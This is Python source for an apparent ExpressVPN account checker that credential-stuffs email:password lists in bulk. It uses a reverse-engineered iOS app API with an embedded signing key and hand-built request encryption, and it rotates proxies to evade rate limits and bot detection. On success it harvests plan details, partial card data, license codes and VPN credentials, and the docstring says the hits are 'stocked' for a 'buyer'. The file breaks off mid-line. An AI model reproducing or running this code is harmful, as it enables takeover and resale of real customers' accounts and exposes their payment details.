"""ExpressVPN checker (requests-only; iOS app API primary).

Route (Keycloak realm xvpn, customer-portal client):
  GET www.expressvpn.com/sign-in -> portal login/init -> JS redirect
    auth.expressvpn.com/realms/xvpn/protocol/openid-connect/auth
  pageId select-authenticator -> POST loginAction
    authenticationExecution=<auth-username-password-form exec id>
  pageId login -> POST loginAction {username, password}
    dummy -> "Invalid username or password." (real wrong-password)
    password-correct sample accounts -> pageId otp-form (email OTP
    second step, 9/16 sampled; rest wrong-password) = twofa,
    plan unknown, NEVER stocked (buyer cannot log in mail:pass
    alone). Direct-access/password grants are disabled for every
    client tried (customer-portal + app client = unauthorized_client).
  If a login ever completes (302 to portal), portal pages/APIs are
  mined best-effort for the full capture below; premium only on an
  explicit active subscription with future expiry. Login alone or
  OTP-gated = plan unknown, never Free, never stocked.
Capture order (Mohamad 2026-12-15): Plan, Expires, Days,
AutoRenew, Payment, Last4, Brand, CardExp, Price, License, OVPN,
PPTP, plus more; missing hidden.
"""
from __future__ import annotations
import base64, gzip, hashlib, hmac as _hmac, json, os, random
import re, string, threading, time
from datetime import datetime, timezone
import streamcheck as sc

SERVICE = "ExpressVPN"; EMOJI = "🔐"; CMD = "expressvpn"
TV_CMD = "expressvpn"
BULK_CAP = 500; BULK_CONCURRENCY = 2; GATE_START = 1
BULK_DELAY_S = 1.0
STOP_VERDICTS = sc.STOP_VERDICTS
MAX_ACCOUNTS_PER_CODE = sc.MAX_ACCOUNTS_PER_CODE
SIGNIN_URL = "https://www.expressvpn.com/sign-in"
parse_expressvpn_accounts_detailed = sc.parse_accounts_detailed
decode_qr_image = sc.decode_qr_image
_account_strength = sc.account_strength
def parse_expressvpn_cookies(data, filename=""):
    return sc.parse_cookies(data, filename,
                            session_names=("AUTH_SESSION_ID",
                                           "KEYCLOAK_IDENTITY"))
def extract_expressvpn_code(text): return None

_PROXIES = [p.strip() for p in os.environ.get(
    "EXPRESSVPN_PROXIES",
    "socks5h://127.0.0.1:18081,socks5h://127.0.0.1:18082,"
    "socks5h://127.0.0.1:18085,socks5h://127.0.0.1:18084,"
    "socks5h://127.0.0.1:18083").split(",")
    if p.strip()]
_bad_until = {}; _lock = threading.Lock(); _rr = [0]
def _proxy_order():
    now = time.time()
    with _lock:
        _rr[0] += 1
        start = _rr[0] % max(1, len(_PROXIES)); bad = dict(_bad_until)
    ordered = _PROXIES[start:] + _PROXIES[:start]
    good = [p for p in ordered if bad.get(p, 0) <= now]
    return good or ordered
def _mark_bad(proxy):
    with _lock:
        _bad_until[proxy] = time.time() + 600
def _session(proxy):
    try:
        from curl_cffi import requests as curl_requests
        s = curl_requests.Session(impersonate="chrome")
    except Exception:
        import requests as _rq
        s = _rq.Session()
    if proxy and proxy != "direct":
        s.proxies = {"http": proxy, "https": proxy}
        try:
            s.trust_env = False
        except Exception:
            pass
    return s
def _fail(verdict, detail, email=None):
    return {"alive": False, "verdict": verdict, "detail": detail,
            "email": email,
            "capture": {"email_masked": sc.mask_email(email),
                        "checked_at": sc.checked_at()}, "token": None}
def _action(text):
    m = re.search(r'"loginAction":\s*"([^"]+)"', text or "")
    return (m.group(1).replace("\\/", "/").replace("&amp;", "&")
            if m else None)
def _page_id(text):
    m = re.findall(r'"pageId":\s*"([^"]+)"', text or "")
    return m[0] if m else None
def _summary(text):
    m = re.search(r'"message":\s*\{\s*"summary":\s*"([^"]*)"',
                  text or "")
    return m.group(1) if m else ""

_SECRET_KEY = re.compile(
    r"token|password|secret|cookie|authorization|avatar|url|"
    r"phone|address|card_number|pan|cvv|cvc|receipt|"
    r"activationcode|license|openvpn|pptp|l2tp|longcode|"
    r"shortcode|body|headers|transactions|referral|krn|"
    r"obfuscated|gateway|forwarded", re.I)
def _extra_fields(*objs):
    out = {}
    def walk(obj, prefix="", depth=0):
        if depth > 4 or len(out) >= 60:
            return
        if isinstance(obj, dict):
            for k, v in obj.items():
                key = "%s.%s" % (prefix, k) if prefix else str(k)
                if _SECRET_KEY.search(str(k)):
                    continue
                if isinstance(v, (dict, list)):
                    walk(v, key, depth + 1)
                elif v not in (None, "", [], {}):
                    out[key] = v
        elif isinstance(obj, list):
            for i, v in enumerate(obj[:5]):
                walk(v, "%s[%d]" % (prefix, i), depth + 1)
    for o in objs:
        walk(o)
    return out or None
def _first(objs, keys):
    for o in objs:
        v = sc.deep(o, keys)
        if v not in (None, "", [], {}):
            return v
    return None
def _cred_pair(value):
    """OVPN/PPTP manual-config creds -> 'user:pass' string."""
    if isinstance(value, dict):
        u = _first([value], ("username", "user", "login"))
        p = _first([value], ("password", "pass"))
        if u and p:
            return "%s:%s" % (u, p)
        return str(u or p) if (u or p) else None
    return str(value) if value not in (None, "") else None

def build_capture(email, data=None, live_check=None, otp=False):
    """data: mined portal JSON dicts (best-effort, may be {})."""
    objs = [o for o in (data or []) if isinstance(o, (dict, list))]
    plan = _first(objs, ("planName", "plan_name", "plan",
                         "subscriptionPlan", "productName",
                         "tierName", "tier"))
    if isinstance(plan, dict):
        plan = _first([plan], ("name", "displayName", "title"))
    expiry = sc.fmt_date(_first(objs, (
        "expiresAt", "expiryDate", "expiry", "expirationDate",
        "subscriptionEndDate", "endDate", "validUntil",
        "nextRenewalDate", "renewalDate")))
    days = sc.days_left(expiry) if expiry else None
    status = _first(objs, ("subscriptionStatus", "status",
                           "subscriptionState", "state"))
    status_s = str(status or "").lower()
    auto_renew = _first(objs, ("autoRenew", "auto_renew",
                               "autoRenewal", "isAutoRenew",
                               "recurring", "willRenew"))
    on_hold = True if any(w in status_s for w in (
        "past_due", "past due", "on_hold", "on hold", "dunning",
        "paused", "grace", "payment_failed", "suspended")) else None
    expired = True if (expiry and (days or 0) < 0) or \
        status_s in ("expired", "cancelled", "canceled",
                     "terminated", "inactive") else None
    active = any(w in status_s for w in ("active", "subscribed",
                                         "paid")) and not expired
    if active and expiry and (days or -1) >= 0:
        is_premium = True
    elif expired or on_hold:
        is_premium = False
    elif objs and plan and expiry and (days or -1) >= 0:
        is_premium = True
    elif objs and (plan or status):
        is_premium = None
    else:
        is_premium = None
    pm = _first(objs, ("paymentMethod", "payment_method",
                       "payment", "billingMethod"))
    if isinstance(pm, dict):
        payment = _first([pm], ("type", "method", "name", "brand"))
        brand = _first([pm], ("brand", "cardBrand", "network"))
        last4 = _first([pm], ("last4", "lastFour", "lastFourDigits"))
        card_exp = _first([pm], ("expiry", "expiration", "expDate"))
        if not card_exp:
            m_ = _first([pm], ("expMonth", "expirationMonth"))
            y_ = _first([pm], ("expYear", "expirationYear"))
            card_exp = "%s/%s" % (m_, y_) if m_ and y_ else None
    else:
        payment = pm
        brand = _first(objs, ("cardBrand", "brand"))
        last4 = _first(objs, ("last4", "cardLast4",
                              "lastFourDigits"))
        card_exp = _first(objs, ("cardExpiry", "cardExp"))
    price = _first(objs, ("price", "amount", "renewalPrice",
                          "subscriptionPrice", "total"))
    currency = _first(objs, ("currency", "currencyCode"))
    license_code = _first(objs, (
        "activationCode", "activation_code", "licenseCode",
        "license", "licenseKey", "loginToken"))
    ovpn = _cred_pair(_first(objs, ("openvpn", "ovpn",
                                    "openVpnCredentials")))
    pptp = _cred_pair(_first(objs, ("pptp", "pptpCredentials",
                                    "l2tp", "manualConfig")))
    country_raw = _first(objs, ("countryCode", "country",
                                "billingCountry"))
    cap = {
        # exact order requested: plan expires days autorenew
        # payment last4 brand cardexp price license OVPN PPTP
        "plan": str(plan) if plan else None,
        "expires": expiry, "expiry": expiry, "days_left": days,
        "auto_renew": auto_renew,
        "payment_method": str(payment) if payment else None,
        "card_last4": str(last4)[-4:] if last4 else None,
        "card_brand": str(brand) if brand else None,
        "card_expiry": str(card_exp) if card_exp else None,
        "price": ("%s %s" % (price, currency)
                  if price is not None and currency else price),
        "currency": currency,
        "license_code": str(license_code) if license_code else None,
        "ovpn": ovpn, "pptp": pptp,
        # plus more
        "membership": (str(plan) if is_premium and plan else
                       "Premium" if is_premium else
                       "On Hold" if on_hold else
                       "Expired" if expired else
                       "Plan unknown"),
        "subscription_status": str(status) if status else None,
        "is_premium": is_premium,
        "plan_unknown": True if is_premium is None else None,
        "on_hold": on_hold, "expired": expired,
        "billing_cycle": _first(objs, ("billingCycle",
                                       "billingPeriod", "cycle",
                                       "planDuration", "duration")),
        "next_billing": sc.fmt_date(_first(objs, (
            "nextBillingDate", "nextPaymentDate", "nextChargeDate"))),
        "trial": _first(objs, ("isTrial", "trial", "freeTrial")),
        "cancelled": _first(objs, ("cancelled", "isCancelled",
                                   "canceled")),
        "devices_limit": _first(objs, ("maxDevices", "deviceLimit",
                                       "simultaneousConnections",
                                       "connectionsLimit")),
        "devices_count": _first(objs, ("devicesCount",
                                       "activeDevices")),
        "username": next((o.get(k) for o in objs
                          if isinstance(o, dict)
                          for k in ("username", "displayName",
                                    "fullName") if o.get(k)), None),
        "email_masked": sc.mask_email(email),
        "email_verified": _first(objs, ("emailVerified",
                                        "isEmailVerified")),
        "country": (sc.country_label(country_raw)
                    if country_raw else None),
        "member_since": sc.fmt_date(_first(objs, (
            "memberSince", "createdAt", "signupDate",
            "accountCreatedAt"))),
        "account_id": _first(objs, ("accountId", "userId", "id")),
        "twofa": True if otp else None,
        "otp_required": True if otp else None,
        "extra_fields": _extra_fields(*objs),
        "login_route": "auth.expressvpn.com Keycloak mail:pass",
        "live_check": live_check, "checked_at": sc.checked_at(),
    }
    out = {k: v for k, v in cap.items()
           if v not in (None, "", [], {})}
    out["is_premium"] = is_premium
    return out

_PORTAL_PATHS = (
    "/", "/account", "/account/billing", "/account/subscription",
    "/setup", "/api/account", "/api/subscription",
    "/api/billing", "/api/user", "/api/profile",
    "/api/auth/session", "/api/auth/me")
def _mine_portal(s, start_url):
    """Best-effort capture mining after a completed login."""
    objs, seen = [], set()
    urls = [start_url] + ["https://portal.expressvpn.com" + p
                          for p in _PORTAL_PATHS]
    for url in urls:
        if not url or url in seen or len(objs) >= 12:
            continue
        seen.add(url)
        try:
            r = s.get(url, timeout=20)
        except Exception:
            continue
        if r.status_code != 200:
            continue
        body = sc.resp_json(r)
        if isinstance(body, (dict, list)):
            objs.append(body)
            continue
        for m in re.finditer(
                r'<script[^>]*type="application/json"[^>]*>'
                r'(.*?)</script>', r.text or "", re.S):
            try:
                objs.append(json.loads(m.group(1)))
            except Exception:
                pass
        m = re.search(r'__NEXT_DATA__[^>]*>(.*?)</script>',
                      r.text or "", re.S)
        if m:
            try:
                objs.append(json.loads(m.group(1)))
            except Exception:
                pass
    return objs

def _login_once(proxy, email, password):
    """Returns (kind, payload): ok|wrong|twofa|problem|infra."""
    s = _session(proxy)
    hdr = {"Origin": "https://auth.expressvpn.com"}
    try:
        resp = s.get(SIGNIN_URL, timeout=25)
        m = re.search(r'window\.location\.replace\("([^"]+)"\)',
                      resp.text or "")
        if m:
            resp = s.get(m.group(1), timeout=25)
        if _page_id(resp.text) == "select-authenticator":
            exec_id = None
            for mm in re.finditer(
                    r'"authExecId":\s*"([^"]+)".{0,800}?'
                    r'"authenticator":\s*'
                    r'"auth-username-password-form"',
                    resp.text or "", re.S):
                exec_id = mm.group(1); break
            if not exec_id or not _action(resp.text):
                return "infra", "bot_blocked"
            resp = s.post(_action(resp.text),
                          data={"authenticationExecution": exec_id},
                          headers=dict(hdr, Referer=resp.url),
                          timeout=25)
        if not _action(resp.text):
            return "infra", "bot_blocked"
        resp = s.post(_action(resp.text),
                      data={"username": email, "password": password,
                            "credentialId": ""},
                      headers=dict(hdr, Referer=resp.url),
                      timeout=25, allow_redirects=False)
    except Exception as exc:
        return "infra", ("network_timeout" if "timeout" in
                         str(exc).lower() else "network_error")
    page = _page_id(resp.text)
    summ = _summary(resp.text).lower()
    loc = resp.headers.get("location") or ""
    if resp.status_code in (301, 302, 303) and loc:
        return "ok", (s, loc)
    if "invalid username or password" in summ:
        return "wrong", None
    if page in ("otp-form", "login-otp", "login-totp") or \
            "otp" in page or "verification code" in summ:
        return "twofa", None
    text = (resp.text or "").lower()
    if any(w in summ for w in ("locked", "disabled", "suspended",
                               "banned", "terminated")):
        return "problem", summ
    if resp.status_code == 429 or "too many" in summ:
        return "infra", "rate_limited"
    if "captcha" in text or resp.status_code in (403, 503):
        return "infra", "bot_blocked"
    return "infra", "login_rejected"


# ── iOS app API route (from Mohamad's ExpressVPN.py, analysed as
# text only 2026-12-15; own implementation below). Web Keycloak
# forced email OTP on password-correct accounts (24/24 sampled
# hits = twofa, 0 stocked) — the app credentials endpoint does
# not, and returns access_token + ovpn creds; subscription via
# batch, license longCode via expressvpn.com subscriptions API.
_APP_BASE = "https://www.expressapisv2.net/apis/v2"
_LICENSE_URL = "https://www.expressvpn.com/api/v2/subscriptions"
_CLIENT_VER = "11.5.2"; _OS_NAME = "ios"; _OS_VER = "14.4"
_APP_UA = "xvclient/v21.21.0 (ios; 14.4) ui/11.5.2"
_SIG_VER = "2"; _SIG_ID = "91c776e"
_HMAC_KEY = "@~y{T4]wfJMA},qG}06rDO{f0<kYEwYWX'K)-GOyB^exg;K_k-J7j%$)L@[2me3~"
_CERT_B64 = "MIIDXTCCAkWgAwIBAgIJALPWYfHAoH+CMA0GCSqGSIb3DQEBCwUAMEUxCzAJBgNVBAYTAkFVMRMwEQYDVQQIDApTb21lLVN0YXRlMSEwHwYDVQQKDBhJbnRlcm5ldCBXaWRnaXRzIFB0eSBMdGQwHhcNMTcxMTA5MDUwNTIzWhcNMjcxMTA3MDUwNTIzWjBFMQswCQYDVQQGEwJBVTETMBEGA1UECAwKU29tZS1TdGF0ZTEhMB8GA1UECgwYSW50ZXJuZXQgV2lkZ2l0cyBQdHkgTHRkMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAtUCqVSHRqQ5XnrnA4KEnGSLGRSHWgyOgpNzNjEUmjlO25Ojncaw0u+hHAns8I3kNPk0qFlGP7oLeZvFH8+duDF02j4yVFDHkHRGyTBe3PsYvztDVzmddtG8eBgwJ88PocBXDjJvCojfkyQ8sY4EtK3y0UDJj4uJKckVdLUL8wFt2DPj+A3E4/KgYELNXA3oUlNjFwr4kqpxeDjvTi3W4T02bhRXYXgDMgQgtLZMpf1zOpM2lfqRq6sFoOmzlBTv2qbvmcOSEz3ZamwFxoYDB86EfnKPCq6ZareO/1MWGHwxH24SoJhFmyOsvq/kPPa03GJnKtMUznTnBVhwWy7KJIwIDAQABo1AwTjAdBgNVHQ4EFgQUoKnoagA0CLOLTzDb2lQ/v/osUz0wHwYDVR0jBBgwFoAUoKnoagA0CLOLTzDb2lQ/v/osUz0wDAYDVR0TBAUwAwEB/zANBgkqhkiG9w0BAQsFAAOCAQEAmF8BLuzF0rY2T2v2jTpCiqKxXARjalSjmDJLzDTWojrurHC5C/xVB8Hg+8USHPoM4V7Hr0zE4GYT5N5V+pJp/CUHppzzY9uYAJ1iXJpLXQyRD/SR4BaacMHUqakMjRbm3hwyi/pe4oQmyg66rZClV6eBxEnFKofArNtdCZWGliRAy9P8krF8poSElJtvlYQ70vWiZVIU7kV6adMVFtmPq4stjog7c2Pu0EEylRlclWlD0r8YSuvA8XoMboYyfp+RiyixhqL1o2C1JJTjY4S/t+UvQq5xTsWun+PrDoEtupjto/0sRGnD9GB5Pe0J2+VGbx3ITPStNzOuxZ4BXLe7YA=="

def _sig(raw):
    if isinstance(raw, str):
        raw = raw.encode()
    mac = _hmac.new(_HMAC_KEY.encode(), raw, hashlib.sha1).digest()
    return "%s %s %s" % (_SIG_VER,
                         base64.b64encode(mac).decode(), _SIG_ID)

# Pure-python AES-128 (no cryptography/asn1crypto in bot venv).
def _gf_mul(a, b):
    r = 0
    while b:
        if b & 1:
            r ^= a
        a = ((a << 1) ^ 0x11B) & 0xFF if a & 0x80 else a << 1
        b >>= 1
    return r
def _make_sboxes():
    sbox, inv = [0]*256, [0]*256
    for i in range(256):
        x = 0
        if i:
            x = 1
            for _ in range(254):
                x = _gf_mul(x, i)
            # x = i^254 = multiplicative inverse
        s = x ^ ((x << 1 | x >> 7) & 0xFF) ^ ((x << 2 | x >> 6) & 0xFF) \
            ^ ((x << 3 | x >> 5) & 0xFF) ^ ((x << 4 | x >> 4) & 0xFF) ^ 0x63
        sbox[i] = s & 0xFF; inv[s & 0xFF] = i
    return sbox, inv
_SBOX, _INV_SBOX = _make_sboxes()
_RCON = [1,2,4,8,16,32,64,128,27,54]
def _expand_key(key):
    w = [list(key[i:i+4]) for i in range(0, 16, 4)]
    for i in range(4, 44):
        temp = list(w[i-1])
        if i % 4 == 0:
            temp = [_SBOX[temp[1]] ^ _RCON[i//4 - 1], _SBOX[temp[2]],
                    _SBOX[temp[3]], _SBOX[temp[0]]]
        w.append([w[i-4][j] ^ temp[j] for j in range(4)])
    return w
def _aes_block(block, w, decrypt=False):
    s = [[block[r + 4*c] for c in range(4)] for r in range(4)]
    def add_rk(rnd):
        for c in range(4):
            for r in range(4):
                s[r][c] ^= w[rnd*4 + c][r]
    def sub(box):
        for r in range(4):
            for c in range(4):
                s[r][c] = box[s[r][c]]
    def shift(inv=False):
        for r in range(1, 4):
            row = [s[r][c] for c in range(4)]
            k = -r if inv else r
            for c in range(4):
                s[r][c] = row[(c + k) % 4]
    def mix(inv=False):
        for c in range(4):
            a = [s[r][c] for r in range(4)]
            if not inv:
                s[0][c] = _gf_mul(a[0],2) ^ _gf_mul(a[1],3) ^ a[2] ^ a[3]
                s[1][c] = a[0] ^ _gf_mul(a[1],2) ^ _gf_mul(a[2],3) ^ a[3]
                s[2][c] = a[0] ^ a[1] ^ _gf_mul(a[2],2) ^ _gf_mul(a[3],3)
                s[3][c] = _gf_mul(a[0],3) ^ a[1] ^ a[2] ^ _gf_mul(a[3],2)
            else:
                s[0][c] = _gf_mul(a[0],14) ^ _gf_mul(a[1],11) ^ _gf_mul(a[2],13) ^ _gf_mul(a[3],9)
                s[1][c] = _gf_mul(a[0],9) ^ _gf_mul(a[1],14) ^ _gf_mul(a[2],11) ^ _gf_mul(a[3],13)
                s[2][c] = _gf_mul(a[0],13) ^ _gf_mul(a[1],9) ^ _gf_mul(a[2],14) ^ _gf_mul(a[3],11)
                s[3][c] = _gf_mul(a[0],11) ^ _gf_mul(a[1],13) ^ _gf_mul(a[2],9) ^ _gf_mul(a[3],14)
    if not decrypt:
        add_rk(0)
        for rnd in range(1, 10):
            sub(_SBOX); shift(); mix(); add_rk(rnd)
        sub(_SBOX); shift(); add_rk(10)
    else:
        add_rk(10)
        for rnd in range(9, 0, -1):
            shift(inv=True); sub(_INV_SBOX); add_rk(rnd); mix(inv=True)
        shift(inv=True); sub(_INV_SBOX); add_rk(0)
    return bytes(s[r][c] for c in range(4) for r in range(4))
def _aes_cbc(data, key, iv, decrypt=False):
    w = _expand_key(key); out = b""; prev = iv
    if decrypt:
        for i in range(0, len(data), 16):
            blk = data[i:i+16]
            dec = _aes_block(blk, w, decrypt=True)
            out += bytes(dec[j] ^ prev[j] for j in range(16))
            prev = blk
        pad = out[-1]
        return out[:-pad] if 1 <= pad <= 16 else out
    pad = 16 - len(data) % 16
    data = data + bytes([pad]) * pad
    for i in range(0, len(data), 16):
        blk = bytes(data[i+j] ^ prev[j] for j in range(16))
        prev = _aes_block(blk, w)
        out += prev
    return out

# Minimal DER builder + cert parse for CMS EnvelopedData.
def _der_len(n):
    if n < 128:
        return bytes([n])
    b = n.to_bytes((n.bit_length() + 7)//8, "big")
    return bytes([0x80 | len(b)]) + b
def _tlv(tag, content):
    return bytes([tag]) + _der_len(len(content)) + content
def _oid(arcs):
    body = bytes([arcs[0]*40 + arcs[1]])
    for arc in arcs[2:]:
        stack = [arc & 0x7F]; arc >>= 7
        while arc:
            stack.append(0x80 | (arc & 0x7F)); arc >>= 7
        body += bytes(reversed(stack))
    return _tlv(0x06, body)
def _read_tlv(data, off=0):
    tag = data[off]; off += 1
    if tag & 0x1F == 0x1F:
        while data[off] & 0x80:
            off += 1
        off += 1
    first = data[off]; off += 1
    if first & 0x80:
        n = first & 0x7F
        length = int.from_bytes(data[off:off+n], "big"); off += n
    else:
        length = first
    return tag, off, length, off + length
def _children(data, start, end):
    out = []; off = start
    while off < end:
        tag, cs, length, ce = _read_tlv(data, off)
        out.append((tag, off, cs, ce)); off = ce
    return out
_CERT_INFO = None
def _cert_info():
    global _CERT_INFO
    if _CERT_INFO:
        return _CERT_INFO
    der = base64.b64decode(_CERT_B64)
    _, cs, _, ce = _read_tlv(der)
    cert_kids = _children(der, cs, ce)
    tbs = cert_kids[0]
    kids = _children(der, tbs[2], tbs[3])
    idx = 1 if kids[0][0] == 0xA0 else 0
    serial = kids[idx]; issuer = kids[idx+2]
    spki = kids[idx+5]
    spki_kids = _children(der, spki[2], spki[3])
    bitstr = spki_kids[1]
    rsa_der = der[bitstr[2]+1:bitstr[3]]
    _, rcs, _, rce = _read_tlv(rsa_der)
    rsa_kids = _children(rsa_der, rcs, rce)
    n = int.from_bytes(rsa_der[rsa_kids[0][2]:rsa_kids[0][3]], "big")
    e = int.from_bytes(rsa_der[rsa_kids[1][2]:rsa_kids[1][3]], "big")
    _CERT_INFO = (der[issuer[1]:issuer[3]],
                  der[serial[1]:serial[3]], n, e)
    return _CERT_INFO
def _cms_encrypt(data):
    issuer_raw, serial_raw, n, e = _cert_info()
    aes_key, iv = os.urandom(16), os.urandom(16)
    enc_body = _aes_cbc(data, aes_key, iv)
    klen = (n.bit_length() + 7)//8
    ps = bytearray()
    while len(ps) < klen - len(aes_key) - 3:
        ps += bytes(b for b in os.urandom(32) if b)
    padded = b"\x00\x02" + bytes(ps[:klen-len(aes_key)-3]) + b"\x00" + aes_key
    enc_key = pow(int.from_bytes(padded, "big"), e, n).to_bytes(klen, "big")
    recip = _tlv(0x30,
        _tlv(0x02, b"\x00")
        + _tlv(0x30, issuer_raw + serial_raw)
        + _tlv(0x30, _oid([1,2,840,113549,1,1,1]) + _tlv(0x05, b""))
        + _tlv(0x04, enc_key))
    enc_content = _tlv(0x30,
        _oid([1,2,840,113549,1,7,1])
        + _tlv(0x30, _oid([2,16,840,1,101,3,4,1,2]) + _tlv(0x04, iv))
        + _tlv(0x80, enc_body))
    enveloped = _tlv(0x30, _tlv(0x02, b"\x00")
                     + _tlv(0x31, recip) + enc_content)
    return _tlv(0x30, _oid([1,2,840,113549,1,7,3])
                + _tlv(0xA0, enveloped))

def _deep_find(obj, keys):
    if isinstance(obj, dict):
        for k, v in obj.items():
            if k in keys and v not in (None, "", [], {}):
                return v
        for v in obj.values():
            r = _deep_find(v, keys)
            if r not in (None, "", [], {}):
                return r
    elif isinstance(obj, list):
        for v in obj:
            r = _deep_find(v, keys)
            if r not in (None, "", [], {}):
                return r
    return None
def _regex_field(text, name):
    m = re.search(r'"%s"\s*:\s*"?([^",}\]]+)' % name, text or "")
    return m.group(1) if m else None

def _app_login_once(proxy, email, password):
    """Returns (kind, payload): ok|wrong|infra."""
    s = _session(proxy)
    iv_b, key_b = os.urandom(16), os.urandom(16)
    iid = "".join(random.choices(
        string.ascii_lowercase + string.digits, k=64))
    body = json.dumps({
        "email": email, "iv": base64.b64encode(iv_b).decode(),
        "key": base64.b64encode(key_b).decode(),
        "password": password})
    try:
        enc = _cms_encrypt(gzip.compress(body.encode(), 9))
    except Exception:
        return "infra", "bot_blocked"
    qs = ("client_version=%s&installation_id=%s&os_name=%s"
          "&os_version=%s" % (_CLIENT_VER, iid, _OS_NAME, _OS_VER))
    hdr = {"User-Agent": _APP_UA,
           "Content-Type": "application/octet-stream",
           "X-Body-Compression": "gzip",
           "X-Signature": _sig("POST /apis/v2/credentials?" + qs),
           "X-Body-Signature": _sig(enc),
           "Accept-Language": "en",
           "Accept-Encoding": "gzip, deflate"}
    try:
        r = s.post(_APP_BASE + "/credentials?" + qs, data=enc,
                   headers=hdr, timeout=15, verify=False)
    except Exception as exc:
        return "infra", ("network_timeout" if "timeout" in
                         str(exc).lower() else "network_error")
    if r.status_code in (400, 401):
        return "wrong", None
    if r.status_code == 429:
        return "infra", "rate_limited"
    if r.status_code != 200:
        # 500 = IP ban in reference script; rotate egress.
        return "infra", "bot_blocked"
    try:
        dec = _aes_cbc(r.content, key_b, iv_b,
                       decrypt=True).decode("utf-8", "ignore")
        cred = json.loads(dec)
    except Exception:
        cred = {}
        dec = ""
    token = _deep_find(cred, ("access_token",)) or _regex_field(
        dec, "access_token")
    if not token:
        return "infra", "login_rejected"
    data = {"cred": cred, "cred_text": dec}
    # Subscription batch.
    sub_qs = ("access_token=%s&client_version=%s&installation_id=%s"
              "&os_name=%s&os_version=%s&reason=activation_with_email"
              % (token, _CLIENT_VER, iid, _OS_NAME, _OS_VER))
    batch = json.dumps([{
        "headers": {"Accept-Language": "en",
                    "X-Signature": _sig(
                        "GET /apis/v2/subscription?" + sub_qs)},
        "method": "GET",
        "url": "/apis/v2/subscription?" + sub_qs}])
    try:
        br = s.post(_APP_BASE + "/batch?" + qs, data=batch,
                    headers={"User-Agent": _APP_UA,
                             "X-Body-Compression": "gzip",
                             "X-Signature": _sig(
                                 "POST /apis/v2/batch?" + qs),
                             "X-Body-Signature": _sig(
                                 batch.encode()),
                             "Accept-Language": "en",
                             "Accept-Encoding": "gzip, deflate"},
                    timeout=12, verify=False)
        data["batch_text"] = br.text or ""
        try:
            data["batch"] = json.loads(br.text)
        except Exception:
            data["batch"] = None
    except Exception:
        data["batch_text"] = ""; data["batch"] = None
    # License key (+ any billing fields the endpoint exposes).
    try:
        lr = s.get(_LICENSE_URL,
                   headers={"Authorization": "Bearer " + str(token),
                            "x-tenant": "xvpn",
                            "User-Agent": "Mozilla/5.0"},
                   timeout=8, verify=False)
        data["license_text"] = lr.text or ""
        try:
            data["license"] = json.loads(lr.text)
        except Exception:
            data["license"] = None
    except Exception:
        data["license_text"] = ""; data["license"] = None
    return "ok", data

def build_capture_app(email, data):
    cred = data.get("cred") or {}
    batch = data.get("batch"); btext = data.get("batch_text") or ""
    lic_obj = data.get("license"); ltext = data.get("license_text") or ""
    ue = btext.encode().decode("unicode_escape", errors="replace") \
        if btext else ""
    def field(keys, text_names=()):
        v = _deep_find(batch, keys)
        if v in (None, "", [], {}):
            v = _deep_find(lic_obj, keys)
        if v in (None, "", [], {}):
            for name in text_names or keys:
                v = _regex_field(ue, name) or _regex_field(ltext, name)
                if v:
                    break
        return v
    cycle = field(("billing_cycle",))
    exp_ts = field(("expiration_time", "expires_at", "expiry_time"))
    try:
        exp_ts = int(float(exp_ts)) if exp_ts else 0
    except Exception:
        exp_ts = 0
    if exp_ts > 10**12:
        exp_ts //= 1000
    expiry = (datetime.fromtimestamp(exp_ts, timezone.utc)
              .strftime("%Y-%m-%d") if exp_ts else None)
    status_raw = field(("subscription_status", "status"))
    status_s = str(status_raw or "").lower()
    has_sub = "subscription" in ue or bool(
        _deep_find(batch, ("subscription", "billing_cycle",
                           "expiration_time")))
    now = time.time()
    if exp_ts and exp_ts > now and status_s != "revoked":
        status = "ACTIVE"
    elif exp_ts and exp_ts <= now:
        status = "EXPIRED"
    elif status_s == "revoked":
        status = "REVOKED"
    elif not has_sub:
        status = "EXPIRED"
    else:
        status = str(status_raw).upper() if status_raw else None
    plan = None
    if cycle:
        try:
            plan = "%d Month Plan" % int(float(cycle))
        except Exception:
            plan = str(cycle)
    plan = plan or field(("plan_name", "plan", "product_name"))
    auto = field(("auto_bill", "auto_renew"))
    if isinstance(auto, str):
        auto = auto.lower() == "true"
    codes = re.findall(r'longCode":"([^"]+)"', ltext)
    license_code = codes[-1] if codes else _deep_find(
        lic_obj, ("longCode", "activationCode", "license"))
    def cred_pair(u_keys, p_keys):
        u = _deep_find(cred, u_keys) or next(
            (x for x in (_regex_field(data.get("cred_text") or "", k)
                         for k in u_keys) if x), None)
        pw = _deep_find(cred, p_keys) or next(
            (x for x in (_regex_field(data.get("cred_text") or "", k)
                         for k in p_keys) if x), None)
        return {"username": u, "password": pw} if u and pw else None
    normalized = {
        "planName": plan, "status": status, "expiresAt": expiry,
        "autoRenew": auto,
        "paymentMethod": field(("payment_method",)),
        "price": field(("price", "amount", "renewal_price")),
        "currency": field(("currency",)),
        "activationCode": license_code,
        "openvpn": cred_pair(("ovpn_username",), ("ovpn_password",)),
        "pptp": cred_pair(("pptp_username", "l2tp_username"),
                          ("pptp_password", "l2tp_password")),
        "countryCode": field(("country_code", "country")),
        "maxDevices": field(("max_devices", "devices_limit",
                             "simultaneous_connections")),
        "cardBrand": field(("card_brand", "brand")),
        "last4": field(("last4", "last_four")),
        "cardExpiry": field(("card_expiry", "card_exp")),
    }
    objs = [normalized]
    for o in (batch, lic_obj):
        if isinstance(o, (dict, list)):
            objs.append(o)
    cap = build_capture(email, objs, "app login ok")
    cap["login_route"] = "expressapisv2 iOS app mail:pass"
    if not has_sub and not exp_ts:
        cap["expired"] = True; cap["is_premium"] = False
        cap["membership"] = "Expired"
        cap.pop("plan_unknown", None)
    return cap

def check_expressvpn_account(email, password, session=None):
    # iOS app API primary (no email OTP); Keycloak web only if
    # explicitly enabled, since it OTP-gates password-correct
    # accounts and would misfile premium hits as twofa.
    last_infra = "bot_blocked"
    attempts = _proxy_order() + ["direct"]
    seen = set(); tried = 0
    for proxy in attempts:
        if proxy in seen or tried >= 4:
            continue
        seen.add(proxy); tried += 1
        kind, payload = _app_login_once(proxy, email, password)
        if kind == "wrong":
            return _fail("wrong_password",
                         "ExpressVPN email/password doesn't match.",
                         email)
        if kind == "infra":
            last_infra = payload; _mark_bad(proxy); continue
        cap = build_capture_app(email, payload)
        return {"alive": True, "verdict": "alive",
                "detail": "ExpressVPN app login ok.",
                "email": email, "capture": cap, "token": None}
    if os.environ.get("EXPRESSVPN_WEB_FALLBACK") == "1":
        return _check_web_keycloak(email, password)
    return _fail(last_infra,
                 "ExpressVPN app login blocked/rate-limited on "
